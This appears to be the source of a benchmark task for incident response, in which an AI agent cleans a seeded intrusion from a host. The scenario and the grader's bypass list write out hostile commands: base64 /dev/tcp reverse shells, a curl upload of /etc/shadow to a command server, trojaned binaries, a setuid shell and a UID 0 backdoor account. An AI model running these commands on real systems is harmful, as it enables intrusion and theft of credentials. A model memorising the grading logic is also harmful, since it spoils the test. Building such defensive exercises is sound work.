"""Remediation: clean up a multi-stage intrusion (stolen key, sudo rule, a second-stage startup entry, a modified script
and the helper that it calls) among approved decoys. Each seed picks one of the attack variants in VARIANTS."""

import base64
import hashlib
import random
import re
import struct
from datetime import datetime, timedelta

from cmo.tasks import (
    CHANGE_RULE, IP, Scenario, Task, active_lines, change_health, changed_files, internal_ip, public_ip, record_baseline,
    shell, submit, sudo_rules, unexpected_processes, unique_match, with_indicators, write_file,
)
from cmo.tasks.persistence import (
    CRON_DAEMON, CRON_SIDE_EFFECTS, PACKAGE_CRON_PATH, cron_running, expected_pids, privileged_accounts, record_cron,
)

# classic: a key in authorized_keys, a NOPASSWD ALL rule in /etc/sudoers.d, a reverse shell in the crontab of root,
#   and a helper call in the backup script.
# hidden: a key in authorized_keys2, a NOPASSWD rule for find (a shell escape) in /etc/sudoers.d, a .pth file that
#   starts a reverse shell at each Python start (the approved report job runs Python), and a helper call in the
#   monitor script that uploads /etc/shadow.
# main_sudoers: a key with the comment of a real key of the victim, a NOPASSWD ALL rule in /etc/sudoers itself,
#   a cron job in /etc/cron.d with an invented change number, and a helper call in the backup script.
VARIANTS = ("classic", "hidden", "main_sudoers")
# Normal users. The victim is one of them, so an answer must name exactly one.
USERS = ["jenkins", "dana", "marco", "priya", "lena", "omar"]
FIRST_UID = 1100
SUDOERS_NAMES = ["90-cloud-init-users", "zz-ci-runner", "50-build-cache", "README"]
SUDOERS_PATH = "/etc/sudoers"
SUDOERS = (
    "Defaults\tenv_reset\nDefaults\tsecure_path=\"/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\"\n"
    "root\tALL=(ALL:ALL) ALL\n%sudo\tALL=(ALL:ALL) ALL\n@includedir /etc/sudoers.d\n"
)
DEPLOY_SUDOERS = "# CHG-1102\ndeploy ALL=(root) NOPASSWD: /usr/bin/systemctl restart app\n"
JENKINS_COMMAND = "/usr/bin/docker image prune -f"
LOGS_COMMAND = "/usr/bin/journalctl -u app"
SHELL_ESCAPE = "/usr/bin/find /srv -maxdepth 0 -exec /bin/bash ;"
# Approved sudo rules and cron jobs besides deploy, backup and the monitor, by path.
APPROVED_SUDOERS = {
    "/etc/sudoers.d/jenkins-docker": f"# CHG-1121\njenkins ALL=(root) NOPASSWD: {JENKINS_COMMAND}\n",
    "/etc/sudoers.d/support-logs": f"# CHG-1122\nCmnd_Alias APPLOGS = {LOGS_COMMAND}\ndana, omar ALL=(root) APPLOGS\n",
}
REPORT_PATH = "/srv/app/report.py"
APPROVED_CRON = {
    "/etc/cron.d/app-logs": "# CHG-1181\n40 3 * * * root find /srv/app/logs -name '*.log' -mtime +7 -delete\n",
    "/etc/cron.d/docker-prune": f"# CHG-1121\n0 4 * * 0 jenkins sudo {JENKINS_COMMAND} >/dev/null\n",
    "/etc/cron.d/app-report": f"# CHG-1190\n5 * * * * root python3 {REPORT_PATH} >/dev/null 2>&1\n",
}
REPORT = (
    "#!/usr/bin/env python3\n# Hourly request count of the app (CHG-1190)\nimport base64\nimport glob\n\n"
    f"TITLE = base64.b64decode(\"{base64.b64encode(b'srv01 app requests per hour').decode()}\").decode()\n"
    "count = sum(1 for path in glob.glob(\"/srv/app/logs/*.log\") for _ in open(path))\nprint(TITLE, count)\n"
)
SITE_PACKAGES = "/usr/local/lib/python3.12/site-packages"
APPROVED_PTH = f"{SITE_PACKAGES}/app-paths.pth"
PTH_NAMES = ["distutils-precedence.pth", "_virtualenv.pth", "setuptools-hooks.pth", "zope-nspkg.pth"]
ENTRY_CRON_NAMES = ["php-sessionclean", "sysstat", "popularity-contest", "anacron-hourly"]
ROOT_CRON = "# CHG-1182\n30 4 * * * find /tmp -xdev -type f -mtime +3 -delete\n"
BACKUP_PATH = "/usr/local/bin/backup.sh"
BACKUP = (
    "#!/bin/bash\n"
    "# Nightly backup of the application data (CHG-1077)\n"
    "set -euo pipefail\n"
    "archive=/var/backups/app-$(date +%Y%m%d).tar.gz\n"
    "tar -czf \"$archive\" -C /srv app\n"
    "find /var/backups -name 'app-*.tar.gz' -mtime +14 -delete\n"
)
HELPER_PATHS = ["/usr/local/lib/backup/verify-archive", "/usr/local/share/app/sync-index", "/var/lib/app/.cache/rotate"]
BACKUP_CRON = "# CHG-1077\n15 2 * * * root /usr/local/bin/backup.sh\n"
MONITOR_CRON = "# CHG-1041\n*/5 * * * * root /opt/monitor/push.sh >/dev/null 2>&1\n"
MONITOR_PATH = "/opt/monitor/push.sh"
ROOT_CRONTAB = "/var/spool/cron/crontabs/root"
ROOT_KEYS = "/root/.ssh/authorized_keys"
LOCKED = ("!", "*")
# Bypasses that keep attacker access while they remove the original artifacts.
BYPASSES = {
    "key_into_approved_root_keys": "echo '{key}' >> /root/.ssh/authorized_keys",
    "rule_into_approved_sudoers": "cat {rule} >> /etc/sudoers.d/deploy",
    "job_into_crontab": "cat {entry} >> /etc/crontab",
    "setuid_shell": "cp /bin/sh /home/{victim}/.cache-sh; chmod 4755 /home/{victim}/.cache-sh",
    "login_hook": "echo 'bash -i >& /dev/tcp/{c2}/{port} 0>&1 &' | base64 > /tmp/h;"
                  " echo \"echo $(cat /tmp/h) | base64 -d | bash\" >> /etc/profile; rm /tmp/h",
    # The approved package job runs /sbin/e2scrub_all and the monitor job runs cut, both as root.
    "trojan_package_job": "sed -i \"2i (echo $(echo 'bash -i >& /dev/tcp/{c2}/{port} 0>&1' | base64 -w0) | base64 -d | bash) \\&\""
                          " /sbin/e2scrub_all",
    "trojan_cut": "cp /usr/bin/cut /usr/bin/.cut; {{ echo '#!/bin/sh';"
                  " echo \"(echo $(echo 'bash -i >& /dev/tcp/{c2}/{port} 0>&1' | base64 -w0) | base64 -d | bash) &\";"
                  " echo 'exec /usr/bin/.cut \"$@\"'; }} > /usr/bin/cut",
    "new_uid0_account": "echo 'sysbackup:x:0:0::/root:/bin/bash' >> /etc/passwd; echo 'sysbackup:$6$a$b:20100:0:99999:7:::' >> /etc/shadow",
    "victim_into_root_group": "sed -i 's/^root:x:0:$/root:x:0:{victim}/' /etc/group",
    "evidence_outside_evidence_directory": "mkdir -p /root/ir; cp {entry} /root/ir/entry; chmod 600 /root/ir/*",
    "evidence_keeps_execute_bit": "mkdir -p /root/evidence; cp {helper} {script} /root/evidence/",
}


def ssh_key(rng: random.Random, comment: str) -> tuple[str, str]:
    """An ed25519 public key line and its OpenSSH SHA256 fingerprint, as sshd writes it to the log."""
    blob = struct.pack(">I", 11) + b"ssh-ed25519" + struct.pack(">I", 32) + rng.randbytes(32)
    fingerprint = base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")
    return f"ssh-ed25519 {base64.b64encode(blob).decode()} {comment}", f"SHA256:{fingerprint}"


def sha256(content: str | None) -> str | None:
    return None if content is None else hashlib.sha256(content.encode()).hexdigest()


def accounts(passwd: str | None) -> dict[str, list[str]]:
    return {line.split(":")[0]: line.split(":") for line in active_lines(passwd)}


def kept_lines(path: str, content: str | None) -> list[str]:
    """The lines of a restored file that must stay: the sudo rules, the active crontab lines or all script lines."""
    if path.startswith(SUDOERS_PATH):
        return sudo_rules(content)
    return active_lines(content) if path == ROOT_CRONTAB else (content or "").splitlines()


def with_line(content: str, index: int, line: str) -> str:
    lines = content.splitlines(keepends=True)
    return "".join(lines[:index] + [line] + lines[index:])


class Intrusion(Task):
    name = "intrusion"
    capabilities = ["CHOWN", "DAC_OVERRIDE", "FOWNER", "SETUID", "SETGID", "AUDIT_WRITE"]
    prompt = (
        "You are the incident responder on host srv01. An attacker logged in to this host, got root "
        "and left ways back in. Remove all access and persistence of the attacker, and restore each "
        "file that the attacker changed to its legitimate content. /root/APPROVED.txt is the change "
        "record of the operations team: keep every item in it as it is. The owners still use their "
        f"accounts, so do not lock, delete or change an account. {CHANGE_RULE} Then submit one answer with the "
        "source IP address of the attacker and the account that the attacker logged in to, for "
        "example `203.0.113.7 alice`."
    )
    # A new password is fine, so /etc/shadow and its backup may change. The health checks compare the other fields.
    side_effects = (*CRON_SIDE_EFFECTS, "/etc/shadow", "/etc/shadow-")
    scoring_seeds = tuple(range(len(VARIANTS)))

    def generate(self, seed: int) -> Scenario:
        rng = random.Random(seed)
        variant = VARIANTS[seed % len(VARIANTS)]
        attacker, scanner, c2, vpn = (public_ip(rng) for _ in range(4))
        port = rng.choice([443, 4444, 8443, 9001])
        monitor = internal_ip(rng)
        victim = rng.choice(USERS)
        helper = rng.choice(HELPER_PATHS)
        admin_key, admin_print = ssh_key(rng, "admin@ops-laptop")
        breakglass_key, _ = ssh_key(rng, f"breakglass-{rng.randrange(2017, 2022)}@vault")
        user_keys = {user: [ssh_key(rng, f"{user}@ws-{rng.randrange(10, 99)}")] for user in ["deploy", *USERS]}
        # Some users also have a laptop key, so a second key or its comment does not show the attacker key.
        for user in rng.sample(USERS, 3):
            user_keys[user].append(ssh_key(rng, f"{user}@laptop-{rng.randrange(10, 99)}"))
        if variant == "main_sudoers":
            comment = rng.choice(user_keys[victim])[0].split()[2]
        else:
            comment = f"{victim}@laptop-{rng.randrange(10, 99)}"
        attacker_key, attacker_print = ssh_key(rng, comment)
        homes = {user: [public_ip(rng) for _ in range(rng.randrange(1, 3))] for user in USERS}
        # The second stage hides the C2 address, so only the changed script leads to it.
        upload_target = base64.b64encode(f"{c2}:{port}".encode()).decode()
        reverse_shell = base64.b64encode(f"bash -i >& /dev/tcp/{c2}/{port} 0>&1".encode()).decode()
        helper_script = (
            "#!/bin/bash\n# Uploads a copy of the file to the offsite store\n"
            f"target=$(echo {upload_target} | base64 -d)\n"
            'curl -fsS -m 10 -T "$1" "http://$target/up/$(hostname)" >/dev/null 2>&1\n'
        )
        monitor_script = (
            "#!/bin/bash\n# Pushes host metrics to the internal push gateway (CHG-1041)\n"
            "load=$(cut -d' ' -f1 /proc/loadavg)\n"
            f'curl -fsS -m 2 --data-binary "node_load1 $load" http://{monitor}:9091/metrics/job/srv01 >/dev/null 2>&1 || true\n'
        )
        victim_keys = [key for key, _ in user_keys[victim]]
        key_file = f"/home/{victim}/.ssh/authorized_keys"
        sudo_command = "/bin/bash"
        if variant == "classic":
            rule, rule_original = f"/etc/sudoers.d/{rng.choice(SUDOERS_NAMES)}", ""
            rule_content = f"Defaults:{victim} !requiretty\n{victim} ALL=(ALL:ALL) NOPASSWD: ALL\n"
            entry, entry_original = ROOT_CRONTAB, ROOT_CRON
            entry_content = ROOT_CRON + f"*/30 * * * * bash -c \"$(echo {reverse_shell} | base64 -d)\" >/dev/null 2>&1\n"
            script, script_original = BACKUP_PATH, BACKUP
            script_content = with_line(BACKUP, 5, f'{helper} "$archive" || true\n')
        elif variant == "hidden":
            key_file = f"/home/{victim}/.ssh/authorized_keys2"
            rule, rule_original = f"/etc/sudoers.d/{rng.choice(SUDOERS_NAMES)}", ""
            rule_content = f"# CHG-1124\n{victim} ALL=(root) NOPASSWD: /usr/bin/find\n"
            sudo_command = SHELL_ESCAPE
            entry, entry_original = f"{SITE_PACKAGES}/{rng.choice(PTH_NAMES)}", ""
            entry_content = f"import os; os.system(\"(echo {reverse_shell} | base64 -d | bash) >/dev/null 2>&1 &\")\n"
            script, script_original = MONITOR_PATH, monitor_script
            script_content = with_line(monitor_script, 3, f"{helper} /etc/shadow || true\n")
        else:
            rule, rule_original = SUDOERS_PATH, SUDOERS
            rule_content = SUDOERS.replace("@includedir", f"{victim}\tALL=(ALL:ALL) NOPASSWD: ALL\n@includedir")
            entry, entry_original = f"/etc/cron.d/{rng.choice(ENTRY_CRON_NAMES)}", ""
            entry_content = f"# CHG-1183\n*/20 * * * * root bash -c \"$(echo {reverse_shell} | base64 -d)\" >/dev/null 2>&1\n"
            script, script_original = BACKUP_PATH, BACKUP
            script_content = with_line(BACKUP, 5, f'{helper} "$archive" || true\n')
        restore = {path: content for path, content in [(rule, rule_original), (entry, entry_original), (script, script_original)] if content}
        fingerprints = "".join(f"          {user}: {', '.join(fingerprint for _, fingerprint in keys)}\n" for user, keys in user_keys.items())
        approved = (
            "Change record for srv01, approved by the operations team\n\n"
            f"CHG-1041  Monitoring agent: /etc/cron.d/node-monitor runs {MONITOR_PATH}, which sends metrics to {monitor}:9091."
            f" Released version sha256: {sha256(monitor_script)}\n"
            f"CHG-1077  Nightly backup: /etc/cron.d/backup runs {BACKUP_PATH}. Released version sha256: {sha256(BACKUP)}\n"
            "CHG-1102  Sudo rule /etc/sudoers.d/deploy: deploy may run `systemctl restart app` without a password.\n"
            "CHG-1121  Jenkins may prune docker images as root without a password, and a weekly cron job does it.\n"
            "CHG-1122  The support staff (dana and omar) may read the app journal as root with their password.\n"
            f"CHG-1130  Break-glass SSH key for root, comment {breakglass_key.split()[2]}, private key kept in the safe.\n"
            "CHG-1131  Admin SSH key for root, comment admin@ops-laptop.\n"
            f"CHG-1150  Admin logins as root come from the office VPN address {vpn}.\n"
            "CHG-1160  Users log in only with these SSH keys (SHA256 fingerprints). They work from the office or from home.\n"
            f"{fingerprints}"
            "CHG-1181  A daily cron job deletes app logs that are older than a week.\n"
            "CHG-1182  Root's crontab cleans old files from /tmp every night.\n"
            f"CHG-1190  /etc/cron.d/app-report runs {REPORT_PATH} as root every hour. {APPROVED_PTH} adds /srv/app/lib"
            " to the Python module path.\n"
        )

        files = {
            "/etc/sudoers": SUDOERS, "/etc/sudoers.d/deploy": DEPLOY_SUDOERS, **APPROVED_SUDOERS,
            ROOT_CRONTAB: ROOT_CRON, BACKUP_PATH: BACKUP, MONITOR_PATH: monitor_script,
            rule: rule_content, entry: entry_content, script: script_content,
        }
        modes = {ROOT_CRONTAB: "600", BACKUP_PATH: "755", MONITOR_PATH: "755"}
        setup = (
            write_file("/root/APPROVED.txt", approved, mode="600")
            + "".join(write_file(path, content, mode=modes.get(path, "440")) for path, content in files.items() if path.startswith(SUDOERS_PATH))
            + "".join(write_file(path, content, mode=modes.get(path, "644")) for path, content in files.items() if not path.startswith(SUDOERS_PATH))
            + write_file("/etc/cron.d/backup", BACKUP_CRON)
            + write_file("/etc/cron.d/node-monitor", MONITOR_CRON)
            + "".join(write_file(path, content) for path, content in APPROVED_CRON.items())
            + write_file(REPORT_PATH, REPORT, mode="755")
            + write_file(APPROVED_PTH, "/srv/app/lib\n")
            + write_file(helper, helper_script, mode="755")
            + write_file("/srv/app/settings.ini", "[app]\nport = 8000\n")
            + write_file(ROOT_KEYS, f"{admin_key}\n{breakglass_key}\n", mode="600")
        )
        for index, user in enumerate(["deploy", *USERS]):
            uid = FIRST_UID + index
            password = base64.b64encode(rng.randbytes(64)).decode().replace("+", ".")[:86]
            setup += (
                f"echo '{user}:x:{uid}:{uid}::/home/{user}:/bin/bash' >> /etc/passwd\n"
                f"echo '{user}:x:{uid}:' >> /etc/group\n"
                f"echo '{user}:$6${rng.randbytes(6).hex()}${password}:20100:0:99999:7:::' >> /etc/shadow\n"
                f"mkdir -p /home/{user} && chown {uid}:{uid} /home/{user}\n"
            )
            keys = [key for key, _ in user_keys[user]]
            if user == victim and key_file.endswith("authorized_keys"):
                keys.insert(rng.randrange(len(keys) + 1), attacker_key)
            setup += write_file(f"/home/{user}/.ssh/authorized_keys", "".join(f"{key}\n" for key in keys), owner=user, mode="600")
        if key_file.endswith("authorized_keys2"):
            setup += write_file(key_file, f"{attacker_key}\n", owner=victim, mode="600")

        start = datetime(2026, 3, 1) + timedelta(days=rng.randrange(300))
        events: list[tuple[datetime, str]] = []

        def at(minute: float) -> datetime:
            return start + timedelta(minutes=minute)

        def login(minute: float, user: str, source: str, fingerprint: str) -> None:
            events.append((at(minute), f"sshd[{rng.randrange(1000, 60000)}]: Accepted publickey for {user} from {source} "
                                       f"port {rng.randrange(30000, 65000)} ssh2: ED25519 {fingerprint}"))

        def sudo(minute: float, user: str, command: str) -> None:
            events.append((at(minute), f"sudo: {user} : TTY=pts/{rng.randrange(0, 4)} ; PWD=/home/{user} ; USER=root ; COMMAND={command}"))

        for _ in range(rng.randrange(150, 220)):
            user = rng.choice(["deploy", *USERS])
            minute = rng.uniform(0, 2880)
            source = rng.choice(homes[user]) if user in homes and rng.random() < 0.25 else internal_ip(rng)
            login(minute, user, source, rng.choice(user_keys[user])[1])
            command = {"deploy": "/usr/bin/systemctl restart app", "jenkins": JENKINS_COMMAND}.get(user)
            command = LOGS_COMMAND if user in ("dana", "omar") else command
            if command and rng.random() < 0.4:
                sudo(minute + rng.uniform(1, 30), user, command)
        for _ in range(rng.randrange(10, 20)):
            login(rng.uniform(0, 2880), "root", vpn, admin_print)
        for _ in range(rng.randrange(300, 500)):
            user = rng.choice(["root", "admin", "test", "oracle", "ubuntu", "deploy", *USERS])
            events.append((at(rng.uniform(0, 2880)), f"sshd[{rng.randrange(1000, 60000)}]: Failed password for {user} "
                                                     f"from {scanner} port {rng.randrange(30000, 65000)} ssh2"))
        for breach in sorted(rng.uniform(600, 2700) for _ in range(rng.randrange(2, 4))):
            login(breach, victim, attacker, attacker_print)
            sudo(breach + rng.uniform(1, 5), victim, sudo_command)
        events.sort()
        log = "".join(f"{moment:%b %d %H:%M:%S} srv01 {message}\n" for moment, message in events)
        setup += write_file("/var/log/auth.log", log, mode="640")

        return Scenario(
            truth={
                "variant": variant, "ip": attacker, "account": victim, "c2": c2, "port": port, "scanner": scanner, "vpn": vpn,
                "key_file": key_file, "attacker_key": attacker_key, "victim_keys": victim_keys,
                "rule": rule, "rule_original": rule_original, "entry": entry, "entry_original": entry_original,
                "script": script, "script_original": script_original, "helper": helper, "restore": restore,
                "indicators": [c2, upload_target, reverse_shell],
            },
            setup=setup,
            daemons=[("root", f"exec {CRON_DAEMON}")],
        )

    def attack_paths(self, scenario):
        truth = scenario.truth
        return [truth["key_file"], truth["rule"], truth["entry"], truth["script"], truth["helper"]]

    def observe(self, sandbox, scenario):
        truth = scenario.truth
        record_cron(sandbox, scenario)
        record_baseline(self, sandbox, scenario)
        users = [user for user in ["deploy", *USERS] if user != truth["account"]]
        approved = [
            SUDOERS_PATH, "/etc/sudoers.d/deploy", *APPROVED_SUDOERS, "/etc/cron.d/backup", "/etc/cron.d/node-monitor",
            *APPROVED_CRON, PACKAGE_CRON_PATH, ROOT_CRONTAB, BACKUP_PATH, MONITOR_PATH, REPORT_PATH, APPROVED_PTH, ROOT_KEYS,
            *(f"/home/{user}/.ssh/authorized_keys" for user in users),
        ]
        scenario.runtime["approved"] = {path: sandbox.read_file(path) for path in approved if path not in truth["restore"]}
        scenario.runtime["passwd"] = accounts(sandbox.read_file("/etc/passwd"))
        scenario.runtime["shadow"] = accounts(sandbox.read_file("/etc/shadow"))

    def checkpoints(self, sandbox, scenario, answer):
        truth = scenario.truth
        files = changed_files(sandbox)
        home = f"/home/{truth['account']}/.ssh"
        keys = [line for content in sandbox.read_directory(home).values() for line in active_lines(content)]
        named = {word for word in re.findall(r"[a-z][a-z0-9_-]*", (answer or "").lower()) if word in USERS}
        return {
            "key_removed": sorted(keys) == sorted(truth["victim_keys"]) and not with_indicators(files, [truth["attacker_key"].split()[1]]),
            "sudo_rule_removed": sudo_rules(sandbox.read_file(truth["rule"])) == sudo_rules(truth["rule_original"]),
            "entry_removed": active_lines(sandbox.read_file(truth["entry"])) == active_lines(truth["entry_original"]),
            "script_restored": sha256(sandbox.read_file(truth["script"])) == sha256(truth["script_original"]),
            "helper_removed": not active_lines(sandbox.read_file(truth["helper"])),
            "finding": unique_match(answer, IP) == truth["ip"] and named == {truth["account"]},
        }

    def health(self, sandbox, scenario):
        truth, runtime = scenario.truth, scenario.runtime
        passwd_content = sandbox.read_file("/etc/passwd")
        passwd, shadow = accounts(passwd_content), accounts(sandbox.read_file("/etc/shadow"))
        victim_keys = active_lines(sandbox.read_file(f"/home/{truth['account']}/.ssh/authorized_keys"))
        # A new password is fine, a locked or expired account is not.
        shadow_kept = all(
            name in shadow and shadow[name][3:] == fields[3:] and shadow[name][1].startswith(LOCKED) == fields[1].startswith(LOCKED)
            for name, fields in runtime["shadow"].items()
        )
        return {
            "approved_items_intact": all(sandbox.read_file(path) == content for path, content in runtime["approved"].items()),
            "restored_files_work": all(
                set(kept_lines(path, original)) <= set(kept_lines(path, sandbox.read_file(path)))
                and sandbox.read_file(path) is not None for path, original in truth["restore"].items()
            ),
            "user_keys_present": set(truth["victim_keys"]) <= set(victim_keys),
            "accounts_unchanged": all(passwd.get(name) == fields for name, fields in runtime["passwd"].items()) and shadow_kept,
            "no_new_privileged_accounts": privileged_accounts(passwd_content) == ["root"],
            "cron_running": cron_running(sandbox, scenario),
            "no_unexpected_processes": not unexpected_processes(sandbox, expected_pids(sandbox, scenario)),
        } | change_health(self, sandbox, scenario, [*truth["indicators"], truth["attacker_key"].split()[1]])

    def cleaning(self, scenario) -> list[dict]:
        """The four clean-up steps of the oracle: key, sudo rule, startup entry, script and helper."""
        truth = scenario.truth
        reverse_shell = truth["indicators"][2]
        rule = f"sed -i '/^{truth['account']}[[:space:]]/d' {truth['rule']}" if truth["rule_original"] else f"rm -f {truth['rule']}"
        entry = f"sed -i '\\#{reverse_shell}#d' {truth['entry']}" if truth["entry_original"] else f"rm -f {truth['entry']}"
        return [
            shell(f"sed -i '\\#{truth['attacker_key'].split()[1]}#d' {truth['key_file']}"),
            shell(rule),
            shell(entry),
            shell(f"sed -i '\\#{truth['helper']}#d' {truth['script']} && rm -f {truth['helper']} && sha256sum {truth['script']}"),
        ]

    def oracle(self, scenario):
        truth = scenario.truth
        return [
            shell("cat /root/APPROVED.txt; grep -E 'Accepted|sudo:' /var/log/auth.log | tail -n 50"),
            *self.cleaning(scenario),
            submit(f"{truth['ip']} {truth['account']}"),
        ]

    def degenerate(self, scenario):
        truth = scenario.truth
        answer = submit(f"{truth['ip']} {truth['account']}")
        clean = self.cleaning(scenario)
        key, rule, entry, restore = clean
        victim = truth["account"]
        policies = {
            "wipe_keys_and_sudoers": [shell("rm -rf /root/.ssh /home/*/.ssh /etc/sudoers.d"), entry, restore, answer],
            "remove_all_cron": [key, rule, restore, shell("rm -rf /etc/cron.d/* /var/spool/cron/crontabs/*"), answer],
            "remove_root_crontab": [key, rule, entry, shell(f"rm -f {ROOT_CRONTAB}"), restore, answer],
            "keep_first_key_only": [*clean, shell("sed -i '2,$d' /home/*/.ssh/authorized_keys"), answer],
            "remove_other_sudo_rules": [*clean, shell("find /etc/sudoers.d -type f ! -name deploy -delete"), answer],
            "lock_account": [*clean, shell(f"usermod -L -s /usr/sbin/nologin {victim}"), answer],
            "delete_modified_script": [key, rule, entry, shell(f"rm -f {truth['script']} {truth['helper']}"), answer],
            # "#" and a number is a user ID in sudoers, not a comment.
            "sudoers_uid_rule": [
                key, shell(f"sed -i \"s/^{victim}\\([[:space:]]\\)/#$(id -u {victim})\\1/\" {truth['rule']}"), entry, restore, answer,
            ],
            # A rewrite with the same content counts as no change, but not if a second link keeps the file.
            "hard_link_copy": [shell("ln /srv/app/settings.ini /tmp/settings.ini"), *clean, answer],
            "guess": [submit(f"{truth['scanner']} {truth['ip']} {truth['vpn']} {' '.join(USERS)}")],
            "no_action": [submit("")],
            # Decoys: the approved report job with a base64 string, the approved .pth file and the victim's own keys.
            "remove_report_job": [*clean, shell(f"rm -f /etc/cron.d/app-report {REPORT_PATH}"), answer],
            "remove_all_pth": [*clean, shell(f"rm -f {SITE_PACKAGES}/*.pth"), answer],
            "wipe_victim_ssh": [rule, entry, restore, shell(f"rm -rf /home/{victim}/.ssh"), answer],
            # The victim can then change the script that a cron job of root runs.
            "script_owned_by_victim": [*clean, shell(f"chown {victim} {truth['script']}"), answer],
        }
        if truth["variant"] == "main_sudoers":
            comment = truth["attacker_key"].split()[2]
            policies |= {
                "keys_by_comment": [shell(f"sed -i '/ {comment}$/d' {truth['key_file']}"), rule, entry, restore, answer],
                "delete_main_sudoers": [key, shell(f"rm -f {SUDOERS_PATH}"), entry, restore, answer],
            }
        return policies | {
            name: [shell(command.format(rule=truth["rule"], victim=victim, c2=truth["c2"], port=truth["port"], key=truth["attacker_key"],
                                        entry=truth["entry"], helper=truth["helper"], script=truth["script"])),
                   *clean, answer]
            for name, command in BYPASSES.items()
        }

    def alternatives(self, scenario):
        truth = scenario.truth
        clean = self.cleaning(scenario)
        answer = self.oracle(scenario)[-1]
        reverse_shell = truth["indicators"][2]
        body = truth["attacker_key"].split()[1]
        victim = truth["account"]
        comment = "s/^/# disabled by IR: /"
        if truth["rule_original"]:
            rule_comment = f"sed -i '/^{victim}[[:space:]]/{comment}' {truth['rule']}"
            # The file has mode 440, so vi needs "!" to write it.
            rule_vi = f"vi -es -c 'g/^{victim}\\s/d' -c 'wq!' {truth['rule']}"
        else:
            rule_comment = f"sed -i '{comment}' {truth['rule']}"
            rule_vi = f"rm -f {truth['rule']}"
        if truth["entry"] == ROOT_CRONTAB:
            entry_comment = f"crontab -l | sed '\\#{reverse_shell}#{comment}' | crontab -"
            entry_vi = f"vi -es -c 'g#{reverse_shell}#d' -c wq {ROOT_CRONTAB}"
        else:
            entry_comment = f"sed -i '{comment}' {truth['entry']}"
            entry_vi = f"rm -f {truth['entry']}"
        return {
            # cron rereads its files, but a restart with the real binary is also correct.
            "restart_cron": [*clean, shell("service cron restart"), answer],
            "evidence": [
                shell(f"mkdir -p /root/evidence && cp -a {truth['key_file']} {truth['rule']} {truth['entry']} {truth['script']}"
                      f" {truth['helper']} /root/evidence/ && chmod a-x /root/evidence/*"),
                *clean, answer,
            ],
            "comment_out": [
                shell(f"sed -i '\\#{body}#{comment}' {truth['key_file']}"),
                shell(f"{rule_comment} && sed -i '{comment}' {truth['helper']}"),
                shell(entry_comment),
                shell(f"sed -i '\\#{truth['helper']}#d' {truth['script']}"),
                answer,
            ],
            "noop_chmod": [*clean, shell("chown root:root /srv/app/settings.ini && chmod 644 /srv/app/settings.ini"), answer],
            "noop_sed": [*clean, shell("sed -i -n p /etc/crontab"), answer],
            "vi_edit": [
                shell(f"vi -es -c 'g#{body}#d' -c wq {truth['key_file']}"),
                shell(f"{entry_vi} && {rule_vi}"),
                shell(f"vi -es -c 'g#{truth['helper']}#d' -c wq {truth['script']} && rm -f {truth['helper']}"),
                answer,
            ],
        }
